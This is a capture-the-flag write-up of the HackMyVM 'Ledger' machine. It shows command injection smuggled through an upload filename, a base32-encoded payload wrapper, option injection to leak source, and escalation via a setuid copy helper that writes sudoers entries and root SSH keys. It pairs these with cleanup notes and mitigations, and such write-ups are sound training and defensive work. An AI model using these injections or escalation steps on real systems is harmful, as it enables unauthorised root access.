---
layout: page
title: "Ledger - HackMyVM Writeup"
subtitle: "Filename command injection in a Flask accounting portal and setuid ledger-archiver arbitrary root file copy"
permalink: /ctf/writeups/hackmyvm/ledger/
platform: hackmyvm
machine_name: "Ledger"
difficulty: Easy
os: Linux
---

## Machine Information

<div class="hmv-info-card">
  <div class="hmv-card-header">
    <div class="htb-header-left">
      <img src="{{ page.avatar_url | default: ('/assets/images/machines/' | append: page.machine_name | downcase | replace: ' ', '-' | replace: '_', '-' | append: '.png') | relative_url }}" alt="Ledger" class="hmv-avatar-glow" onerror="this.src='{{ '/assets/images/logo.png' | relative_url }}';" />
      <div>
        <h3 class="hmv-machine-title">Ledger</h3>
        <span style="font-size: 0.85rem; color: var(--text-secondary);">Linux</span>
      </div>
    </div>
    <span class="hmv-diff-badge easy">EASY</span>
  </div>

  <div class="hmv-meta-row" style="grid-template-columns: repeat(4, 1fr);">
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">Platform</span>
      <span class="hmv-meta-val orange">HackMyVM</span>
    </div>
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">OS</span>
      <span class="hmv-meta-val">Linux</span>
    </div>
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">Difficulty</span>
      <span class="hmv-meta-val">Easy</span>
    </div>
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">IP Address</span>
      <span class="hmv-meta-val" style="font-family: monospace; font-size: 0.95rem;">DHCP</span>
    </div>
  </div>
</div>

## Attack Path Overview

```mermaid
flowchart TD
    A["Recon: TCP 22 OpenSSH and 5000 Werkzeug/Flask"] --> B["SimpleLedger accounting portal"]
    B --> C["HTML comment hints at uploaded filename passed to hledger import"]
    C --> D["POST /upload: unsanitized multipart filename in shell=True command"]
    D --> E["Filename command injection as www-data"]
    E --> F["Read /opt/ledger-archiver/ledger-archiver.c"]
    F --> G["SUID root ledger-archiver arbitrary file copy"]
    G --> H["Copy /home/finance/user.txt and /root/root.txt; read as www-data"]
    G --> I["Alternate root: write /etc/sudoers.d or /root/.ssh/authorized_keys"]
    H --> J["Capture both flags, clean upload artifacts, verify baseline hashes"]
    I --> J
```

> [!NOTE]
> Ledger is an Easy HackMyVM Linux machine by `noneofyour`. A Flask application
> called **SimpleLedger** accepts CSV uploads and passes the uploaded filename
> directly into an `hledger import` command executed with `shell=True`. A
> base32-encoded payload keeps the multipart filename free of slashes while the
> decoded script runs as `www-data`. A readable source file and a setuid-root
> copy helper then provide a direct arbitrary root file read and two alternate
> root write paths. No browser interaction was required; the solve and evidence
> are reproducible through HTTP requests and terminal output.

---

## Phase 1: Reconnaissance & Enumeration

### 1. Target and Services

The VM was imported as `Ledger-HMV` and attached to the VirtualBox host-only
network at `192.168.56.113`.

| Field | Value |
|-------|-------|
| Machine | HackMyVM #397 - Ledger |
| Creator | `noneofyour` |
| Difficulty / OS | Easy / Debian 13 (trixie), Linux |
| Kernel | `6.12.107+deb13-amd64` x86_64 |
| HMV release date | `21/10/2026` |
| HMV page stats at engagement | `NOT RATED`; first root/user `beehack`; users `34`, roots `34` |
| Target IP / MAC | `192.168.56.113` / `08:00:27:d7:65:af` (DHCP) |
| VM | `Ledger-HMV` (1 vCPU, 2048 MB) |
| SSH | `OpenSSH 10.0p2 Debian 7+deb13u4` |
| Web | `Werkzeug/3.1.8 Python/3.13.5` on TCP/5000 |
| Web title | `SimpleLedger — Internal Accounting` |

The full 65,535-port TCP connect scan found only two open ports:

```text
Not shown: 65533 closed ports
PORT     STATE SERVICE
22/tcp   open  ssh
5000/tcp open  upnp
```

The `upnp` label is simply Nmap's `/etc/services` name for port 5000; the
service is HTTP. The combined default `-sV -sC` scan against ports `22,5000`
stalled on the Werkzeug endpoint and was skipped by the host timeout. Separate
targeted scans completed and identified:

| Port | Observation |
|------|-------------|
| 22/tcp | `OpenSSH 10.0p2 Debian 7+deb13u4`; `ssh-auth-methods` script failed |
| 5000/tcp | `Server: Werkzeug/3.1.8 Python/3.13.5`; title `SimpleLedger — Internal Accounting`; 6,457 B landing page |

### 2. Web Discovery

`http://192.168.56.113:5000/` is a minimal internal accounting console. It
shows `Period: FY2024`, `signed in as accounting`, `hledger 1.32.3 ·
simpleledger-web build 0.9`, and two forms:

- `POST /upload` — multipart field `csvfile`, labeled **Import CSV**
- `GET /report` — fields `account` (default `assets`) and `filter`, labeled
  **Generate report**

`GET /report?account=assets` returns the baseline general-journal total:

```text
-1000.00  assets:bank
--------------------
            -1000.00
```

Common paths such as `robots.txt`, `sitemap.xml`, `.git`, `app.py`, `source`,
`static`, `uploads`, `journal`, `api`, `health`, `login`, `logout`, `admin`,
`backup`, `download`, and `favicon.ico` returned 404. A wordlist pass found only
`/report`; `/upload` is POST-only.

The landing page source contains the intended hint:

```html
<!-- TODO: sanitize uploaded filename before passing it to the hledger import command -->
```

### 3. Report Filter Behaviour

`/report` validates `account` and `filter` with a regex allowlist that accepts
only query-style tokens, relative words, dots, and hyphens:

- `filter=--version` reaches hledger and returns `hledger 1.32.3, linux-x86_64`.
- `filter=-Ocsv` returns CSV output.
- Inputs containing spaces, `=`, `/`, `;`, `|`, `$()`, or other metacharacters
  are rejected with:
  `Invalid query syntax. Use hledger query format (acct:, desc:, date:, amt:, tag:, depth:).`

The allowlist also permits a concatenated short option such as `-fapp.py`.
That makes hledger read `/var/www/simpleledger/app.py` as a second journal file
and leak line 1 in a parse error. This is a useful source-disclosure lead, but
the upload endpoint is the command-execution entry point.

---

## Phase 2: Filename Command Injection

### 1. Vulnerable Upload Handler

The server source is a custom Flask application (`/var/www/simpleledger/app.py`,
9,176 bytes, SHA-256
`3aca6bd7eff33283107e2ef91041ca83da19f3109c4ce6dee273b3739754469b`). The
upload handler does not call the report sanitizer:

```python
filename = f.filename
save_path = os.path.join(UPLOAD_DIR, filename)
f.save(save_path)

cmd = f"hledger -f {JOURNAL} --rules {UPLOAD_DIR}/default.rules import {save_path} 2>&1"
result = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=5)
```

`JOURNAL` is `/var/www/simpleledger/data/company.journal`, `UPLOAD_DIR` is
`/var/www/simpleledger/data`, and the Flask process runs as `www-data`.

A harmless filename with shell metacharacters proves the issue. For example,
submitting a file named `x;uname -a; id;#` causes the shell to run the `uname`
and `id` commands after the failed hledger invocation. The `<pre>` output ends
with:

```text
Linux ledger 6.12.107+deb13-amd64 #1 SMP PREEMPT_DYNAMIC Debian 6.12.107-1 (2026-08-29) x86_64 GNU/Linux
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

The trailing `#` comments out the application's ` 2>&1`. Because the server
returns command stdout/stderr directly in the HTML response, no reverse shell
or listener is required.

### 2. Handling Slashes in the Payload Filename

The filename is saved with `os.path.join(UPLOAD_DIR, filename)` **before** the
shell command runs. A filename containing `/` therefore points into a
non-existent subdirectory under `data/`, `f.save()` fails, and the request
returns HTTP 500. This is the key transport constraint for the payload.

The solve uses **base32** so the outer filename never contains `/`:

```text
x;echo <base32-encoded-script>|base32 -d|bash;#
```

The base32 alphabet is `A-Z2-7=`, so the filename contains no slash, quote,
plus, or newline. Semicolons, spaces, the pipe, and `#` are valid filename
characters and are interpreted by `/bin/sh` after hledger runs. The decoded
script may contain any shell syntax, including paths. Debian provides the
`base32` utility in coreutils. This gives a deterministic, repeatable output
channel over the upload response.

### 3. Foothold Result

The injected commands execute as `www-data` in `/var/www/simpleledger`. Enumeration
from that context found:

```text
uid=33(www-data) gid=33(www-data) groups=33(www-data)
/usr/local/bin/ledger-archiver   -rwsr-xr-x root root 16320
/opt/ledger-archiver/ledger-archiver.c   -rw-r--r-- root root 1423
/home/finance                     drwx------ finance finance
```

The `/home/finance` and `/root` directories are not readable by `www-data`.

---

## Phase 3: Privilege Escalation with `ledger-archiver`

### 1. Setuid Copy Primitive

`/usr/local/bin/ledger-archiver` is a non-standard setuid-root binary. Its
readable source is `/opt/ledger-archiver/ledger-archiver.c` (1,423 bytes,
SHA-256
`c18f14ac08ea0887ccf0b3126c86c2e922c4d1956665a32be4dc9dd7f3bec402`):

```c
int fd_in = open(argv[1], O_RDONLY);
int fd_out = open(argv[2], O_WRONLY | O_CREAT | O_TRUNC, 0644);
/* read source and write destination as the setuid-root process */
```

The helper accepts any source and any destination and performs no path,
owner, or caller validation. Because it runs with effective UID 0, it can read
root-only files and write root-owned files. The destination is created with
mode `0644`, so the copied file is world-readable even when the source was
`0600`.

### 2. Capturing Both Flags

Using the filename injection as transport:

```bash
/usr/local/bin/ledger-archiver /home/finance/user.txt /var/www/simpleledger/data/.l_u
/usr/local/bin/ledger-archiver /root/root.txt /var/www/simpleledger/data/.l_r
base64 -w0 data/.l_u; echo; base64 -w0 data/.l_r
```

The raw sources are mode `0600` and owned by `finance` and `root`, but the
setuid helper reads both. The solver decodes the base64 response in memory,
validates both flag formats and byte lengths, and writes exact raw flag files.

| Tier | Raw source | Flag | Bytes | SHA-256 |
|------|------------|------|-------|---------|
| User | `/home/finance/user.txt` | `HMV{user-8b04d5e3775d298e78455efc5ca404d5}` | 43 | `77caa5ea634f256c3a6c21e6d07c6c501388e4f5aa381e9df98aaa21cb0e3f68` |
| Root | `/root/root.txt` | `HMV{root-9726255eec083aa56dc0449a21b33190}` | 43 | `5ca92f0740270beb23b35b6225631baf05f4f9147afdb9c340f1f727ba2a8bdd` |

Both files are 43 bytes including the trailing LF.

### 3. Alternate Root Execution Paths

The same arbitrary-write primitive was manually validated through two root
execution paths:

1. **`/root/.ssh/authorized_keys`:** `/root/.ssh` exists as `0700 root:root`
   and was empty. A temporary ed25519 key pair was generated as `www-data`;
   `ledger-archiver` copied the public key to `/root/.ssh/authorized_keys`.
   `ssh -o BatchMode=yes -o StrictHostKeyChecking=no -i data/.k root@127.0.0.1 id`
   returned `uid=0(root) gid=0(root) groups=0(root)`. The key was removed and
   `/root/.ssh` was verified empty again.
2. **`/etc/sudoers.d`:** `/etc/sudoers.d` initially contained only `README`.
   A temporary file containing `www-data ALL=(ALL) NOPASSWD: ALL` was copied to
   `/etc/sudoers.d/pwn`; `sudo -n id` returned `uid=0(root) gid=0(root)
   groups=0(root)`. The file was removed, after which `sudo -n id` returned
   `sudo: a password is required` and the directory again contained only
   `README`.

No separate non-SUID root escalation was required or validated. The SUID list
contained the usual Debian utilities plus `/usr/local/bin/ledger-archiver`;
`www-data` had no group-based root access, and no cron or service modification
was used.

---

## Phase 4: Cleanup and Verification

All manual test artifacts were removed after validation:

- `/tmp/z` and `/tmp/r` (manual root-owned flag copies) were deleted as root.
- `/etc/sudoers.d/pwn` and `/root/.ssh/authorized_keys` were deleted.
- Temporary key files, helper files, probes, and upload payloads in
  `/var/www/simpleledger/data` were deleted; `/var/www/simpleledger/out.txt`
  and `profile_test.out` from earlier `hledger -o` probes were removed.

The automated solver performs one final injection that deletes every file in
`data/` except the two baseline files, then lists and hashes the directory in
the same response. The final state is:

```text
company.journal
default.rules
d4c96337fd88f2e5eda53aa81bb04251cba0b76627285294fb6a994185172a86  data/company.journal
e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855  data/default.rules
```

File hashes and modes before and after the engagement:

| Path | Owner / mode | SHA-256 after |
|------|--------------|---------------|
| `/var/www/simpleledger/app.py` | `www-data:www-data` `664` | `3aca6bd7eff33283107e2ef91041ca83da19f3109c4ce6dee273b3739754469b` |
| `/var/www/simpleledger/data/company.journal` | `www-data:www-data` `664` | `d4c96337fd88f2e5eda53aa81bb04251cba0b76627285294fb6a994185172a86` |
| `/var/www/simpleledger/data/default.rules` | `www-data:www-data` `664` | `e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855` |
| `/usr/local/bin/ledger-archiver` | `root:root` `4755` | `7e50d1da170e2af28a4348cc6950d43a79304040cfbc2a678f695f0b1a30ea30` |
| `/etc/passwd` | `root:root` `644` | `5ea987d194ec4004a92f4cc3e4989356373283f299f5e50d2989b1fdc61fc125` |

**Residual caveats:** uploads and test writes changed directory mtimes for
`/var/www/simpleledger`, `/var/www/simpleledger/data`, `/etc/sudoers.d`,
`/root/.ssh`, and `/tmp`. `/etc/passwd` was never modified. Standard
authentication and service logs retain normal entries from the test commands
and were not altered. No payload file, webshell, cron entry, authorized key,
sudoers fragment, or temporary key remains.

No browser screenshots were taken: the target interaction was HTTP/terminal
based, and public-site and HackMyVM checks were done through HTTP automation.

---

## Phase 5: Automated Exploitation

The companion package includes `tools/ledger_solver.py`, a standard-library
solver that repeats the validated path:

1. Checks `/` and `/report?account=assets` for the expected SimpleLedger title,
   filename hint, and baseline journal total.
2. Sends a base32-encoded filename payload that confirms `id` returns
   `www-data`.
3. Uses setuid `ledger-archiver` to copy `/home/finance/user.txt` and
   `/root/root.txt` into `data/.l_u` and `data/.l_r`.
4. Reads both files as base64, validates their exact bytes and SHA-256 values,
   and writes `user.txt`, `user.flag`, `root.txt`, and `root.flag`.
5. Deletes all non-baseline files in `data/` with a final injection, verifies
   the two baseline hashes, and checks the web baseline over HTTP.
6. Writes a sanitized `solver_validation.json` summary without printing raw
   flags.

Example private invocation:

```bash
python3 tools/ledger_solver.py 192.168.56.113 \
  --out /path/to/private/ledger-run
```

`python3 -m py_compile tools/ledger_solver.py` passed. The live run started at
`2026-12-20T00:21:30Z` and completed at `2026-12-20T00:21:31Z` with exit code 0
(elapsed 0.76 s). The solver file SHA-256 is
`96fc84a04b45b5de55840de0c65e63008d322cc11e450386f50b99210f3fa4cc`. Cleanup
was verified, both flags were 43 bytes, and the post-cleanup `/report` baseline
returned HTTP 200.

---

## Flags

| Tier | Flag | Raw file |
|------|------|----------|
| User | `HMV{user-8b04d5e3775d298e78455efc5ca404d5}` | `/home/finance/user.txt` |
| Root | `HMV{root-9726255eec083aa56dc0449a21b33190}` | `/root/root.txt` |

Both files are 43 bytes including the trailing LF. The normalized `.flag`
files in the package contain the same exact bytes for submission compatibility.

---

## Key Takeaways & Mitigation

1. **Never pass user-controlled filenames to a shell command.** Use an argument
   list such as `subprocess.run(["hledger", "-f", JOURNAL, "--rules", RULES,
   "import", save_path], shell=False)` and never interpolate `save_path` into
   a shell string. Escaping characters is not a substitute for `shell=False`.
2. **Sanitize and replace uploaded filenames.** Use a server-generated UUID or
   allow-list extension, reject path separators, and store files outside the
   command's working directory. A character blocklist that misses shell
   metacharacters is not enough.
3. **Avoid option injection in CLI allowlists.** The report filter regex allowed
   relative words and hyphens, so `-fapp.py` was accepted and hledger read a
   second local file. Append `--` to end option parsing where supported and
   validate query values against a strict grammar instead of a permissive
   allowlist.
4. **Do not install a setuid arbitrary-copy helper.** If a privileged operation
   is unavoidable, restrict it to fixed paths, drop privileges, validate real
   paths, and use a narrow interface. `ledger-archiver` lets any local user read
   `/root/root.txt` and write `/etc/sudoers.d/*` or
   `/root/.ssh/authorized_keys`.
5. **Protect root-owned secrets from all setuid helpers.** File mode `0600` on
   `/home/finance/user.txt` and `/root/root.txt` is meaningless when a setuid
   binary can copy any file as UID 0.
6. **Remove implementation hints from production source.** The HTML comment
   explicitly pointed at the vulnerable hledger filename handling. Fix the
   underlying code, not just the comment.
7. **Make cleanup part of the exploit workflow.** Upload payloads, `hledger -o`
   probe files, authorized keys, sudoers fragments, and temporary root copies
   must be deleted and their absence verified. Disclose directory mtime and
   audit-log residual changes honestly.

---

## Sources

- [HackMyVM - Ledger](https://hackmyvm.eu/machine/Ledger/)
- [VulnQuest package evidence](https://github.com/vulnquest58/Writeups_Vulnquest/tree/main/HMV/Linux/Ledger)
- [Python `subprocess` security considerations](https://docs.python.org/3/library/subprocess.html#security-considerations)
- [OWASP Command Injection](https://owasp.org/www-community/attacks/Command_Injection)
- [Flask file upload security](https://flask.palletsprojects.com/en/stable/patterns/fileuploads/)
- [hledger documentation](https://hledger.org/)

---

*Writeup by: vulnquest58 | Date: 20 December 2026*
